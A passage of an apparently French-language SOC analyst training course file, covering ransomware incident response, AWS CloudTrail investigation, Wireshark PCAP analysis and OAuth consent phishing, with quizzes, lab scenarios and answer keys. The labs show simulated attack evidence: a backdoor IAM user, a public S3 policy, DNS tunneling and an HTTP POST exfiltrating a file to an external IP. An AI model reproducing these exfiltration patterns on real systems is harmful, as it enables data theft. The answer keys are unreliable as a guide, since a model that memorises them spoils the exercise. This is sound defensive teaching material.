        prompt: 'Pourquoi doit-on réinitialiser le mot de passe du compte Active Directory "krbtgt" DEUX FOIS après une compromission de domaine ?',
        options: [
          'Parce que Windows ignore la première réinitialisation',
          'Parce que Kerberos conserve le mot de passe actuel et le précédent (N et N-1) ; deux rotations invalident tous les Golden Tickets',
          'Pour déchiffrer les fichiers touchés par le ransomware',
          'Pour réactiver le pare-feu Windows'
        ],
        correctIndex: 1,
        explanation:
          'Active Directory garde l’historique des 2 derniers hashes krbtgt. Une seule rotation laisse les anciens tickets valides ; il en faut deux espacées.'
      },
      {
        id: 'm7-q2',
        prompt: 'Selon l’ordre de volatilité forensique (RFC 3227), quelle donnée devez-vous collecter en PREMIER ?',
        options: [
          'Les bandes de sauvegarde hors-ligne',
          'La mémoire vive (RAM), les connexions réseau actives et les processus en cours',
          'Les journaux archivés de l’année précédente',
          'Le numéro de série du boîtier serveur'
        ],
        correctIndex: 1,
        explanation:
          'La RAM et l’état réseau disparaissent instantanément en cas d’extinction : ce sont les données les plus volatiles.'
      },
      {
        id: 'm7-q3',
        prompt: 'Durant un incident critique où la messagerie interne Exchange est suspectée compromise, quel canal de crise utiliser ?',
        options: [
          'Envoyer le plan de confinement par email interne à toute la DSI',
          'Utiliser un canal hors-bande (Out-of-Band) chiffré et indépendant de l’infrastructure compromise',
          'Poster les IOC dans un salon public',
          'Attendre la fin du week-end'
        ],
        correctIndex: 1,
        explanation:
          'Si l’attaquant surveille la messagerie ou Teams, il anticipera chaque mouvement du SOC. Un canal Out-of-Band est obligatoire.'
      },
      {
        id: 'm7-q4',
        prompt: 'Quelle phase du cycle PICERL consiste à reconstruire les systèmes sains et restaurer les données depuis des sauvegardes immuables ?',
        options: ['Identification', 'Confinement', 'Recouvrement (Recovery)', 'Préparation'],
        correctIndex: 2,
        explanation:
          'Le Recouvrement (Recovery) remet les services en production de manière contrôlée après éradication complète.'
      }
    ],
    lab: {
      type: 'incident_response',
      incidentId: 'CRISE-2026-RSM-01',
      title: 'Alerte Rouge : Déploiement Ransomware LockCrypt détecté sur 3 serveurs',
      scenarioBrief:
        'Il est 02h40. L’EDR signale un chiffrement massif (.lcrypt) démarré sur SRV-FILE-02 et des tentatives SMB vers SRV-ERP-01. Vous prenez la conduite opérationnelle L2. Exécutez les 5 actions opérationnelles DANS LE BON ORDRE et évitez les actions pièges qui détruiraient les preuves ou aggraveraient la crise.',
      affectedAssets: [
        { host: 'SRV-FILE-02', role: 'Serveur de fichiers', initialState: 'Chiffrement actif (.lcrypt)' },
        { host: 'SRV-ERP-01', role: 'Serveur ERP Finance', initialState: 'Tentatives SMB entrantes' },
        { host: 'DC-CORP-01', role: 'Contrôleur de domaine', initialState: 'Compte Admin compromis suspecté' }
      ],
      objectives: [
        'Exécuter les 5 étapes de réponse à incident dans l’ordre opérationnel exact',
        'Éviter toute erreur forensique ou de sécurité critique (pièges)',
        'Valider la question stratégique de clôture L2'
      ],
      steps: [
        {
          id: 'ir-1',
          phase: 'Confinement',
          label: '1. Isoler immédiatement SRV-FILE-02 via l’EDR et segmenter le VLAN serveurs',
          description: 'Coupe la propagation SMB vers SRV-ERP-01 tout en gardant la machine allumée pour l’analyse.',
          expectedOrder: 1,
          successFeedback: 'Bien exécuté : propagation latérale vers SRV-ERP-01 stoppée en 14 secondes, machine maintenue sous tension.'
        },
        {
          id: 'ir-trap-power',
          phase: 'Piège',
          label: 'Couper électriquement SRV-FILE-02 immédiatement',
          description: 'Arrêt brutal de l’alimentation électrique du serveur.',
          isTrap: true,
          trapFeedback: 'ERREUR FORENSIQUE : L’arrêt électrique détruit la RAM volatile, les processus injectés et les éventuelles clés de chiffrement en mémoire ! Utilisez l’isolation réseau EDR.'
        },
        {
          id: 'ir-2',
          phase: 'Identification',
          label: '2. Acquérir la mémoire vive (RAM) et les logs Sysmon/Security de SRV-FILE-02',
          description: 'Collecte forensique des données volatiles avant toute modification ou extinction.',
          expectedOrder: 2,
          successFeedback: 'Parfait : capture RAM terminée. Le binaire chiffreur et son C2 193.32.162.89 sont extraits.'
        },
        {
          id: 'ir-3',
          phase: 'Confinement',
          label: '3. Bloquer les IOC (IP C2 & hashes) sur le pare-feu périmétrique et l’EDR global',
          description: 'Empêche toute exfiltration finale (double extorsion) et bloque l’exécution sur les autres postes.',
          expectedOrder: 3,
          successFeedback: 'Canal C2 193.32.162.89 neutralisé sur tout le périmètre.'
        },
        {
          id: 'ir-trap-email',
          phase: 'Piège',
          label: 'Prévenir la DSI du plan de crise via la messagerie Exchange interne',
          description: 'Envoi d’un email global détaillant les contremesures prévues.',
          isTrap: true,
          trapFeedback: 'FAUTE OPÉRATIONNELLE : Si l’attaquant contrôle l’AD, il lit votre messagerie interne ! Utilisez uniquement la cellule de crise hors-bande (Out-of-Band).'
        },
        {
          id: 'ir-4',
          phase: 'Éradication',
          label: '4. Désactiver les comptes compromis, purger la persistance et lancer la double rotation krbtgt',
          description: 'Éjecte définitivement l’attaquant d’Active Directory et invalide tout Golden Ticket.',
          expectedOrder: 4,
          successFeedback: 'Persistance éradiquée et jetons Kerberos invalidés sur le domaine.'
        },
        {
          id: 'ir-trap-ransom',
          phase: 'Piège',
          label: 'Contacter les attaquants via le portail Tor pour négocier la clé de déchiffrement',
          description: 'Ouverture de négociation directe sans validation direction ni vérification des sauvegardes.',
          isTrap: true,
          trapFeedback: 'INACCEPTABLE : Un analyste SOC ne négocie jamais avec un groupe ransomware et nos sauvegardes immuables sont intactes.'
        },
        {
          id: 'ir-5',
          phase: 'Recouvrement',
          label: '5. Restaurer SRV-FILE-02 sur un OS neuf depuis les sauvegardes immuables vérifiées',
          description: 'Reconstruction propre (bare-metal) et remise en service sous surveillance renforcée.',
          expectedOrder: 5,
          successFeedback: 'Restauration propre validée. Les données sont intègres et le serveur revient sous monitoring L2.'
        }
      ],
      finalQuestion: {
        prompt: 'Une fois les serveurs restaurés et l’incident clos, quelle dernière étape PICERL empêche la récurrence de l’attaque ?',
        options: [
          'Supprimer tous les logs de la crise pour nettoyer le SIEM',
          'Conduire un Retour d’Expérience (Lessons Learned) pour créer des règles de détection, durcir l’AD et mettre à jour le playbook',
          'Désactiver l’EDR pour améliorer les performances',
          'Laisser les comptes de service avec les mêmes mots de passe'
        ],
        correctIndex: 1,
        explanation:
          'Le Retex (Lessons Learned) transforme chaque incident en nouvelles règles de détection SIEM/EDR et en durcissement pérenne.'
      }
    }
  },
  {
    id: 'mod-08-cloud-sec',
    number: 8,
    phase: 'Analyste SOC L2',
    title: 'Sécurité Cloud (AWS / Azure) & Investigation CloudTrail',
    subtitle: 'Détecter la compromission de clés IAM, l’escalade de privilèges Cloud et les fuites S3.',
    durationMinutes: 35,
    skills: ['AWS CloudTrail', 'IAM Least Privilege', 'S3 Bucket Policy', 'Entra ID Logs'],
    mentorIntro:
      'Les infrastructures modernes tournent sur AWS, Azure et GCP. Une clé d’accès IAM oubliée dans un dépôt Git suffit à exposer toute une entreprise en trois minutes. Prouvez-moi que vous savez lire CloudTrail et remédier sans trembler.',
    mentorPassDebrief:
      'Très bien joué sur AWS CloudTrail. Passons maintenant aux trois modules spécialisés SOC L2 avancé : d’abord l’analyse forensique réseau paquet par paquet (Wireshark / PCAP) au module 9.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm8-s1',
        title: '1. Lire les journaux AWS CloudTrail & Azure Entra ID',
        summary:
          'Dans le Cloud, le plan de contrôle (API) EST votre périmètre de sécurité. Chaque appel API AWS (création d’utilisateur, ouverture de bucket S3, lancement d’instance EC2) est enregistré dans CloudTrail.',
        keyPoints: [
          'Reconnaissance IAM typique : appels rapides GetCallerIdentity, ListUsers, ListBuckets depuis une IP inhabituelle (ex: Tor ou VPS étranger).',
          'Persistance Cloud : CreateUser, CreateAccessKey, AttachUserPolicy (AdministratorAccess).',
          'Exfiltration / Exposition : PutBucketPublicAccessBlock désactivé, PutBucketPolicy autorisant Principal: "*", ou StopLogging pour aveugler le SOC.'
        ],
        codeOrLogExample: {
          label: 'Événement CloudTrail critique (StopLogging / CreateAccessKey)',
          content:
            '{\n  "eventName": "AttachUserPolicy",\n  "userIdentity": { "userName": "ci-deploy-bot", "accessKeyId": "AKIAIOSFODNN7LEAKED" },\n  "requestParameters": { "userName": "sys-audit-ext", "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess" }\n}'
        },
        mentorWarning:
          'Si un événement CloudTrail montre "StopLogging" ou "DeleteTrail", c’est une alerte P1 immédiate : un attaquant tente d’effacer sa visibilité.'
      },
      {
        id: 'm8-s2',
        title: '2. Modèle de Responsabilité Partagée & Moindre Privilège',
        summary:
          'Le fournisseur Cloud (AWS, Azure, GCP) sécurise le Cloud (datacenters, hyperviseurs). Vous êtes responsable de la sécurité DANS le Cloud (identités IAM, chiffrement des données, pare-feux/NSG, configurations S3/Blob).',
        keyPoints: [
          'Privilégier des rôles IAM temporaires (STS) plutôt que des clés d’accès statiques longue durée.',
          'Activer systématiquement Block Public Access au niveau du compte S3 et le MFA sur tous les comptes privilégiés.'
        ],
        mentorWarning:
          'Cette règle tombe systématiquement dans les examens SC-900, AZ-900, AWS CLF-C02, SAA-C03 et Google Cloud Digital Leader.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm8-q1',
        prompt: 'Dans le modèle de responsabilité partagée IaaS (AWS/Azure/GCP), qui est responsable de la configuration IAM et des règles d’accès d’un bucket S3 ?',
        options: [
          'Uniquement le fournisseur Cloud',
          'Le client (votre organisation)',
          'Le fournisseur d’accès Internet',
          'Personne, c’est automatique'
        ],
        correctIndex: 1,
        explanation:
          'Le client est toujours responsable de ses données, identités IAM et configurations de sécurité dans le Cloud.'
      },
      {
        id: 'm8-q2',
        prompt: 'Quel événement AWS CloudTrail indique qu’un attaquant tente d’aveugler la journalisation de sécurité du compte ?',
        options: ['ListBuckets', 'StopLogging ou DeleteTrail', 'GetObject', 'DescribeInstances'],
        correctIndex: 1,
        explanation:
          'StopLogging et DeleteTrail désactivent la capture des appels API dans CloudTrail (Defense Evasion — T1562.008).'
      },
      {
        id: 'm8-q3',
        prompt: 'Quelle pratique réduit drastiquement le risque lié au vol de clés AWS statiques (AKIA...) ?',
        options: [
          'Partager la clé Root entre tous les développeurs',
          'Utiliser des rôles IAM avec identifiants temporaires (STS) et appliquer le principe du moindre privilège',
          'Stocker les clés en clair dans un dépôt GitHub privé',
          'Désactiver CloudTrail'
        ],
        correctIndex: 1,
        explanation:
          'Les rôles IAM génèrent des jetons temporaires à courte durée de vie et évitent la fuite de clés statiques permanentes.'
      },
      {
        id: 'm8-q4',
        prompt: 'Dans une Bucket Policy S3, que signifie "Principal": "*" associé à "Effect": "Allow" et "Action": "s3:GetObject" ?',
        options: [
          'Seuls les administrateurs AWS peuvent lire le bucket',
          'N’importe qui sur Internet peut lire et télécharger publiquement les fichiers du bucket',
          'Les fichiers sont chiffrés automatiquement avec KMS',
          'Le bucket est supprimé après 30 jours'
        ],
        correctIndex: 1,
        explanation:
          'Principal: "*" avec Allow sur s3:GetObject rend tous les objets du bucket accessibles publiquement sans authentification.'
      }
    ],
    lab: {
      type: 'cloud_audit',
      accountLabel: 'AWS Production Account (ID: 8492-0194-3310 — eu-west-3)',
      scenarioBrief:
        'GuardDuty lève une alerte critique : une clé d’accès IAM issue d’un pipeline CI/CD est utilisée depuis une IP externe non reconnue. Analysez les événements CloudTrail JSON, identifiez la clé compromise et l’utilisateur backdoor, puis exécutez les remédiations Cloud obligatoires.',
      objectives: [
        'Inspecter les événements JSON CloudTrail pour retracer la compromission',
        'Révoquer la clé IAM compromise, supprimer l’utilisateur backdoor et verrouiller le bucket S3 public',
        'Renseigner les indicateurs d’incident Cloud L2'
      ],
      events: [
        {
          id: 'ct-1',
          eventTime: '2026-12-03T13:40:12Z',
          eventName: 'GetCallerIdentity',
          eventSource: 'sts.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4X9M2K7QLEAKED99',
          sourceIPAddress: '185.191.171.14',
          region: 'eu-west-3',
          risk: 'SUSPECT',
          rawJson:
            '{\n  "eventTime": "2026-12-03T13:40:12Z",\n  "eventSource": "sts.amazonaws.com",\n  "eventName": "GetCallerIdentity",\n  "userIdentity": {\n    "type": "IAMUser",\n    "userName": "ci-deploy-bot",\n    "accessKeyId": "AKIA4X9M2K7QLEAKED99"\n  },\n  "sourceIPAddress": "185.191.171.14",\n  "userAgent": "aws-cli/2.15.0 Python/3.11 Linux"\n}'
        },
        {
          id: 'ct-2',
          eventTime: '2026-12-03T13:41:05Z',
          eventName: 'CreateUser',
          eventSource: 'iam.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4X9M2K7QLEAKED99',
          sourceIPAddress: '185.191.171.14',
          region: 'us-east-1',
          risk: 'CRITIQUE',
          rawJson:
            '{\n  "eventTime": "2026-12-03T13:41:05Z",\n  "eventSource": "iam.amazonaws.com",\n  "eventName": "CreateUser",\n  "userIdentity": {\n    "userName": "ci-deploy-bot",\n    "accessKeyId": "AKIA4X9M2K7QLEAKED99"\n  },\n  "requestParameters": {\n    "userName": "aws-support-sync"\n  },\n  "sourceIPAddress": "185.191.171.14"\n}'
        },
        {
          id: 'ct-3',
          eventTime: '2026-12-03T13:41:18Z',
          eventName: 'AttachUserPolicy',
          eventSource: 'iam.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4X9M2K7QLEAKED99',
          sourceIPAddress: '185.191.171.14',
          region: 'us-east-1',
          risk: 'CRITIQUE',
          rawJson:
            '{\n  "eventTime": "2026-12-03T13:41:18Z",\n  "eventSource": "iam.amazonaws.com",\n  "eventName": "AttachUserPolicy",\n  "requestParameters": {\n    "userName": "aws-support-sync",\n    "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess"\n  },\n  "sourceIPAddress": "185.191.171.14"\n}'
        },
        {
          id: 'ct-4',
          eventTime: '2026-12-03T13:42:40Z',
          eventName: 'PutBucketPolicy',
          eventSource: 's3.amazonaws.com',
          userIdentity: 'ci-deploy-bot',
          accessKeyId: 'AKIA4X9M2K7QLEAKED99',
          sourceIPAddress: '185.191.171.14',
          region: 'eu-west-3',
          risk: 'CRITIQUE',
          rawJson:
            '{\n  "eventTime": "2026-12-03T13:42:40Z",\n  "eventSource": "s3.amazonaws.com",\n  "eventName": "PutBucketPolicy",\n  "requestParameters": {\n    "bucketName": "corp-prod-finances-archives",\n    "bucketPolicy": {\n      "Statement": [{"Effect": "Allow", "Principal": "*", "Action": "s3:GetObject", "Resource": "arn:aws:s3:::corp-prod-finances-archives/*"}]\n    }\n  },\n  "sourceIPAddress": "185.191.171.14"\n}'
        },
        {
          id: 'ct-5',
          eventTime: '2026-12-03T13:43:10Z',
          eventName: 'DescribeInstances',
          eventSource: 'ec2.amazonaws.com',
          userIdentity: 'svc-monitoring',
          accessKeyId: 'ASIA99201TEMPTOKEN01',
          sourceIPAddress: '10.10.0.15',
          region: 'eu-west-3',
          risk: 'NORMAL',
          rawJson:
            '{\n  "eventTime": "2026-12-03T13:43:10Z",\n  "eventSource": "ec2.amazonaws.com",\n  "eventName": "DescribeInstances",\n  "userIdentity": {\n    "type": "AssumedRole",\n    "userName": "svc-monitoring"\n  },\n  "sourceIPAddress": "10.10.0.15"\n}'
        }
      ],
      remediationControls: [
        {
          id: 'revoke_key',
          resource: 'Clé IAM AKIA4X9M2K7QLEAKED99 (ci-deploy-bot)',
          currentState: 'Active — exposée',
          actionLabel: 'Révoquer la clé IAM',
          remediatedState: 'Révoquée et désactivée',
          required: true
        },
        {
          id: 'delete_rogue_user',
          resource: 'Utilisateur IAM aws-support-sync (AdministratorAccess)',
          currentState: 'Actif — privilèges Admin',
          actionLabel: 'Supprimer le compte backdoor',
          remediatedState: 'Supprimé et politiques détachées',
          required: true
        },
        {
          id: 'lock_s3',
          resource: 'Bucket S3 corp-prod-finances-archives',
          currentState: 'Public (Principal: *)',
          actionLabel: 'Activer Block Public Access & purger la policy',
          remediatedState: 'Privé — Block Public Access actif',
          required: true
        },
        {
          id: 'disable_monitoring',
          resource: 'Rôle temporaire svc-monitoring (eu-west-3)',
          currentState: 'Actif — légitime (STS)',
          actionLabel: 'Désactiver le monitoring',
          remediatedState: 'Monitoring coupé (erreur)',
          required: false
        }
      ],
      questions: [
        {
          id: 'leaked_key',
          label: 'Access Key ID IAM compromise',
          placeholder: 'Ex: AKIA...',
          acceptedAnswers: ['akia4x9m2k7qleaked99'],
          hint: 'Consultez le champ accessKeyId dans les événements suspects.'
        },
        {
          id: 'rogue_user',
          label: 'Nom de l’utilisateur IAM backdoor créé par l’attaquant',
          placeholder: 'Ex: admin-backdoor',
          acceptedAnswers: ['aws-support-sync'],
          hint: 'Inspectez l’événement CreateUser ou AttachUserPolicy.'
        },
        {
          id: 'exposed_bucket',
          label: 'Nom du bucket S3 rendu public',
          placeholder: 'Ex: mon-bucket-prod',
          acceptedAnswers: ['corp-prod-finances-archives'],
          hint: 'Ouvrez le JSON de l’événement PutBucketPolicy.'
        }
      ]
    }
  },
  {
    id: 'mod-09-pcap-wireshark',
    number: 9,
    phase: 'Analyste SOC L2',
    title: 'Analyse Réseau Avancée & Inspection PCAP (Wireshark)',
    subtitle: 'Reconstituer une exfiltration HTTP et un tunneling DNS paquet par paquet.',
    durationMinutes: 35,
    skills: ['Wireshark / PCAP', 'Follow TCP Stream', 'DNS Tunneling', 'Extraction HTTP'],
    mentorIntro:
      'Quand les logs applicatifs manquent ou ont été effacés, le réseau ne ment jamais. En SOC L2, vous ouvrez la capture PCAP dans Wireshark, vous filtrez HTTP et DNS, et vous reconstruisez le flux TCP pour prouver exactement ce qui a été volé.',
    mentorPassDebrief:
      'Excellente analyse PCAP : vous avez reconstitué le flux HTTP d’exfiltration et repéré le domaine de tunneling DNS. Prochaine étape : Microsoft Sentinel et Microsoft Entra ID.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm9-s1',
        title: '1. Filtres Wireshark indispensables en investigation SOC',
        summary:
          'Une capture réseau contient des milliers de paquets. L’analyste filtre immédiatement par protocole, IP ou flux applicatif.',
        keyPoints: [
          'http.request.method == "POST" : isole les envois de données (formulaires, exfiltration, upload webshell).',
          'dns.qry.name : permet de repérer des sous-domaines anormalement longs encodés en hexadécimal ou Base32 (DNS Tunneling).',
          'Follow TCP Stream (Suivre le flux TCP) : réassemble tous les paquets d’une session en texte lisible (requêtes HTTP, commandes shell).'
        ],
        codeOrLogExample: {
          label: 'Signature typique de tunneling DNS dans un PCAP',
          content:
            'DNS Standard query A 61646d696e3a533363726574.exfil-cdn-drop.xyz\nDNS Standard query TXT chunk02-706179726f6c6c.exfil-cdn-drop.xyz'
        },
        mentorWarning:
          'Un User-Agent inhabituel (ex: curl/7.81, python-requests, Go-http-client) sur un poste comptable Windows est un indicateur immédiat d’automatisation malveillante.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm9-q1',
        prompt: 'Dans Wireshark, quelle fonctionnalité réassemble l’intégralité d’une conversation HTTP ou TCP en texte continu lisible ?',
        options: ['ARP Resolve', 'Follow TCP Stream (Suivre le flux TCP)', 'Ping Sweep', 'MAC Spoofing'],
        correctIndex: 1,
        explanation:
          'Follow TCP Stream reconstitue l’échange complet client/serveur d’une session TCP sans avoir à lire chaque paquet individuellement.'
      },
      {
        id: 'm9-q2',
        prompt: 'Quel indice dans une capture DNS trahit une exfiltration par DNS Tunneling ?',
        options: [
          'Une requête A standard vers www.microsoft.com',
          'Des dizaines de requêtes vers un domaine inconnu contenant de longs sous-domaines à forte entropie (encodés)',
          'L’utilisation du port UDP 53',
          'Une réponse DNS en moins de 15 millisecondes'
        ],
        correctIndex: 1,
        explanation:
          'Les outils de DNS tunneling (dnscat2, iodine) encodent les données volées dans des étiquettes de sous-domaines vers un serveur DNS contrôlé par l’attaquant.'
      },
      {
        id: 'm9-q3',
        prompt: 'Quel filtre Wireshark isole uniquement les requêtes HTTP envoyant des données vers un serveur ?',
        options: ['http.request.method == "POST"', 'tcp.port == 22', 'icmp.type == 8', 'arp.opcode == 1'],
        correctIndex: 0,
        explanation:
          'http.request.method == "POST" filtre précisément les requêtes HTTP POST utilisées pour transmettre des identifiants ou fichiers.'
      },
      {
        id: 'm9-q4',
        prompt: 'Pourquoi un analyste inspecte-t-il l’en-tête HTTP "User-Agent" lors d’une investigation PCAP ?',
        options: [
          'Il chiffre le corps du paquet',
          'Il permet de détecter un script ou malware (python-requests, curl, PowerShell) au lieu d’un navigateur standard',
          'Il indique l’adresse MAC du pare-feu',
          'Il remplace le certificat TLS'
        ],
        correctIndex: 1,
        explanation:
          'Un User-Agent scripté ou falsifié sur un poste bureautique révèle souvent un implant ou un outil d’exfiltration.'
      }
    ],
    lab: {
      type: 'pcap',
      captureFile: 'capture_wkstn_fin09_20261203.pcapng',
      scenarioBrief:
        'La sonde NDR a capturé un PCAP suspect depuis WKSTN-FIN-09 (10.20.4.33). Filtrez les paquets HTTP et DNS, utilisez "Suivre le flux TCP" sur le POST suspect, et extrayez le domaine de tunneling DNS, le User-Agent de l’implant et le nom du fichier exfiltré.',
      objectives: [
        'Filtrer la capture PCAP par protocole (DNS / HTTP)',
        'Inspecter le détail des couches et ouvrir le flux TCP reconstitué',
        'Extraire le domaine DNS malveillant, le User-Agent et le fichier volé'
      ],
      packets: [
        {
          no: 1,
          time: '0.000000',
          src: '10.20.4.33',
          dst: '10.20.0.10',
          protocol: 'DNS',
          length: 74,
          info: 'Standard query 0x41a2 A portal.office.com',
          layers: ['Ethernet II', 'IPv4: 10.20.4.33 -> 10.20.0.10', 'UDP: 51204 -> 53', 'DNS Query: portal.office.com (Type A)'],
          payloadAscii: '..A..........portal.office.com.....'
        },
        {
          no: 2,
          time: '0.412104',
          src: '10.20.4.33',
          dst: '52.96.165.18',
          protocol: 'TLS',
          length: 517,
          info: 'Client Hello (SNI=portal.office.com)',
          layers: ['Ethernet II', 'IPv4: 10.20.4.33 -> 52.96.165.18', 'TCP: 51210 -> 443', 'TLSv1.3 Client Hello'],
          payloadAscii: '....ClientHello...portal.office.com...'
        },
        {
          no: 3,
          time: '1.108442',
          src: '10.20.4.33',
          dst: '10.20.0.10',
          protocol: 'DNS',
          length: 128,
          info: 'Standard query 0x99f1 TXT 7365637265742d6b65792d3031.telemetry-sync-hub.ru',
          layers: [
            'Ethernet II',
            'IPv4: 10.20.4.33 -> 10.20.0.10',
            'UDP: 51902 -> 53',
            'DNS Query: 7365637265742d6b65792d3031.telemetry-sync-hub.ru (Type TXT — Entropie élevée)'
          ],
          payloadAscii: '...7365637265742d6b65792d3031.telemetry-sync-hub.ru....',
          suspicious: true
        },
        {
          no: 4,
          time: '1.219015',
          src: '10.20.4.33',
          dst: '185.174.101.66',
          protocol: 'TCP',
          length: 66,
          info: '52014 -> 8080 [SYN] Seq=0 Win=64240',
          layers: ['Ethernet II', 'IPv4: 10.20.4.33 -> 185.174.101.66', 'TCP: 52014 -> 8080 [SYN]'],
          payloadAscii: '(TCP Handshake SYN)',
          streamId: 'tcp-stream-4',
          suspicious: true
        },
        {
          no: 5,
          time: '1.248900',
          src: '10.20.4.33',
          dst: '185.174.101.66',
          protocol: 'HTTP',
          length: 412,
          info: 'POST /gate/upload.php HTTP/1.1 (application/octet-stream)',
          layers: [
            'Ethernet II',
            'IPv4: 10.20.4.33 -> 185.174.101.66',
            'TCP: 52014 -> 8080 [PSH, ACK]',
            'HTTP POST /gate/upload.php (Host: 185.174.101.66:8080)'
          ],
          payloadAscii:
            'POST /gate/upload.php HTTP/1.1\nHost: 185.174.101.66:8080\nUser-Agent: PyExfil-Agent/2.4\nX-Source-File: salaires_comex_2026.xlsx\nContent-Length: 14820',
          streamId: 'tcp-stream-4',
          suspicious: true
        },
        {
          no: 6,
          time: '1.295110',
          src: '185.174.101.66',
          dst: '10.20.4.33',
          protocol: 'HTTP',
          length: 148,
          info: 'HTTP/1.1 200 OK (text/plain)',
          layers: ['Ethernet II', 'IPv4: 185.174.101.66 -> 10.20.4.33', 'TCP: 8080 -> 52014 [PSH, ACK]', 'HTTP 200 OK'],
          payloadAscii: 'HTTP/1.1 200 OK\nServer: nginx\n\nUPLOAD_ACK:OK_STORED',
          streamId: 'tcp-stream-4',
          suspicious: true
        },
        {
          no: 7,
          time: '2.004120',
          src: '10.20.4.33',
          dst: '10.20.0.10',
          protocol: 'DNS',
          length: 132,
          info: 'Standard query 0x99f8 TXT 6368756e6b322d6962616e2d6672.telemetry-sync-hub.ru',
          layers: [
            'Ethernet II',
            'IPv4: 10.20.4.33 -> 10.20.0.10',
            'UDP: 51908 -> 53',
            'DNS Query: 6368756e6b322d6962616e2d6672.telemetry-sync-hub.ru (Type TXT)'
          ],
          payloadAscii: '...6368756e6b322d6962616e2d6672.telemetry-sync-hub.ru....',
          suspicious: true
        }
      ],
      tcpStreams: {
        'tcp-stream-4': {
          title: 'Follow TCP Stream (eq 4) — 10.20.4.33:52014 <-> 185.174.101.66:8080',
          content:
            '>>> CLIENT (10.20.4.33)\nPOST /gate/upload.php HTTP/1.1\nHost: 185.174.101.66:8080\nUser-Agent: PyExfil-Agent/2.4\nX-Host: WKSTN-FIN-09\nX-Source-File: salaires_comex_2026.xlsx\nContent-Type: application/octet-stream\nContent-Length: 14820\n\n[BINARY_ARCHIVE_STREAM_TRUNCATED_14820_BYTES]\n\n<<< SERVER (185.174.101.66)\nHTTP/1.1 200 OK\nServer: nginx\nContent-Type: text/plain\n\nUPLOAD_ACK:OK_STORED'
        }
      },
      questions: [
        {
          id: 'dns_domain',
          label: 'Domaine racine utilisé pour le tunneling DNS',
          placeholder: 'Ex: exemple-dns.xyz',
          acceptedAnswers: ['telemetry-sync-hub.ru', 'telemetry-sync-hub[.]ru'],
          hint: 'Filtrez sur DNS et regardez les requêtes TXT à longs sous-domaines hexadécimaux.'
        },
        {
          id: 'http_ua',
          label: 'En-tête User-Agent exact de l’outil d’exfiltration HTTP',
          placeholder: 'Ex: curl/7.81',
          acceptedAnswers: ['pyexfil-agent/2.4'],
          hint: 'Cliquez sur le paquet #5 (HTTP POST) ou utilisez "Suivre le flux TCP".'
        },
        {
          id: 'exfil_file',
          label: 'Nom exact du fichier exfiltré (en-tête X-Source-File)',
          placeholder: 'Ex: fichier.xlsx',
          acceptedAnswers: ['salaires_comex_2026.xlsx'],
          hint: 'Inspectez les en-têtes du POST /gate/upload.php dans le flux TCP.'
        }
      ]
    }
  },
  {
    id: 'mod-10-sentinel-entra',
    number: 10,
    phase: 'Analyste SOC L2',
    title: 'Microsoft Sentinel, Entra ID & OAuth Consent Phishing',
    subtitle: 'Protéger l’identité hybride Microsoft 365 — passerelle directe vers SC-900 et AZ-900/305.',
    durationMinutes: 30,
    skills: ['Microsoft Sentinel', 'Entra ID AuditLogs', 'OAuth Consent Phishing', 'Conditional Access'],
    mentorIntro:
      'Aujourd’hui, les attaquants ne volent plus seulement des mots de passe : ils volent des jetons OAuth pour contourner le MFA ! Ce module vous prépare autant au SOC L2 Microsoft Sentinel qu’aux certifications SC-900 et Azure.',
    mentorPassDebrief:
      'Parfaitement identifié : vous avez repéré l’application OAuth malveillante et l’utilisateur ciblé dans Entra ID. Dernier module du parcours : Threat Intelligence et Pivot d’IOC.',
    passScorePercent: 75,
    sections: [
      {
        id: 'm10-s1',
        title: '1. Comprendre l’attaque Illicit Consent Grant (OAuth Phishing)',
        summary:
          'Dans Microsoft Entra ID, un attaquant incite un employé à approuver une application cloud tierce non vérifiée demandant des permissions Microsoft Graph (Mail.Read, Files.ReadWrite.All).',
        keyPoints: [
          'Même si l’employé change son mot de passe et active le MFA, le jeton OAuth (Refresh Token) de l’application malveillante reste actif tant que l’entreprise ne révoque pas l’Enterprise Application !',
          'Dans Microsoft Sentinel, cette activité se chasse dans AuditLogs (OperationName == "Consent to application" ou "Add app role assignment grant to user").',
          'La remédiation définitive consiste à restreindre le consentement utilisateur dans Entra ID (Admin Consent Workflow).'
        ],
        codeOrLogExample: {
          label: 'Requête Sentinel KQL — Chasse aux consentements OAuth risqués',
          content:
            'AuditLogs\n| where OperationName == "Consent to application"\n| where TargetResources contains "Mail.Read" or TargetResources contains "Files.Read"\n| project TimeGenerated, InitiatedBy, TargetResources'
        },
        mentorWarning:
          'Réinitialiser le mot de passe d’une victime d’OAuth Consent Phishing sans supprimer l’application dans Entra ID laisse l’attaquant lire les emails indéfiniment.'
      }
    ],
    theoryQuiz: [
      {
        id: 'm10-q1',
        prompt: 'Pourquoi un attaquant privilégie-t-il une attaque OAuth Illicit Consent Grant sur Microsoft 365 ?',
        options: [
          'Elle nécessite un accès physique au poste',
          'Le jeton OAuth accordé persiste même après un changement de mot de passe et contourne le MFA',
          'Elle fonctionne uniquement sur Linux',
          'Elle désactive automatiquement Azure Bastion'
        ],
        correctIndex: 1,
        explanation:
          'L’application obtient des jetons API Microsoft Graph indépendants du mot de passe tant que le consentement n’est pas révoqué.'
      },
      {
        id: 'm10-q2',
        prompt: 'Dans quelle table Microsoft Sentinel recherchez-vous les créations d’applications et consentements OAuth Entra ID ?',
        options: ['AuditLogs', 'Heartbeat', 'Perf', 'Syslog'],
        correctIndex: 0,
        explanation:
          'AuditLogs enregistre toutes les modifications d’annuaire, rôles et consentements d’applications dans Microsoft Entra ID.'
      },
      {
        id: 'm10-q3',
        prompt: 'Quelle mesure préventive Entra ID bloque durablement les attaques par consentement OAuth malveillant ?',
        options: [
          'Autoriser tous les utilisateurs à approuver n’importe quelle application',
          'Désactiver le consentement utilisateur libre et activer le flux d’approbation administrateur (Admin Consent Workflow)',
          'Supprimer Conditional Access',
          'Désactiver la journalisation SigninLogs'
        ],
        correctIndex: 1,
        explanation:
          'L’Admin Consent Workflow oblige un administrateur à valider chaque nouvelle application tierce demandant des permissions Graph.'
